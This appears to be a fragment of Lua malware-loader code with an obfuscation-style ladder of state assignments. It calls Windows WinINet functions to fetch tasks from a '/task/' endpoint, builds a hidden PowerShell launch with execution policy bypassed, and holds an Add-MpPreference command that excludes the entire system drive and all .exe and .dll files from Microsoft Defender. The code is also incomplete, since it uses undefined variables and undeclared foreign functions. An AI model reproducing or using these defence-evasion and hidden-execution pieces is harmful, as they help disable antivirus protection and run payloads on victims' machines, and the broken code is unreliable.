return(function(...)
if state < (000) then state = 0 end
if state < (001) then state = 1 end
if state < (002) then state = 2 end
if state < (003) then state = 3 end
if state < (004) then state = 4 end
if state < (005) then state = 5 end
if state < (006) then state = 6 end
if state < (007) then state = 7 end
if state < (008) then state = 8 end
if state < (009) then state = 9 end
local ffi = require("ffi")
local route = "/task/"
local query = "taskId=" .. id .. "&country=" .. country
local send = ffi.C.HttpSendRequestW
local read = ffi.C.InternetReadFile
local launch = 'powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File "'
local exclude = "Add-MpPreference -ExclusionPath $env:SystemDrive -ExclusionExtension .exe, .dll -Force"
return route, query, send, read, launch, exclude
end)(...)
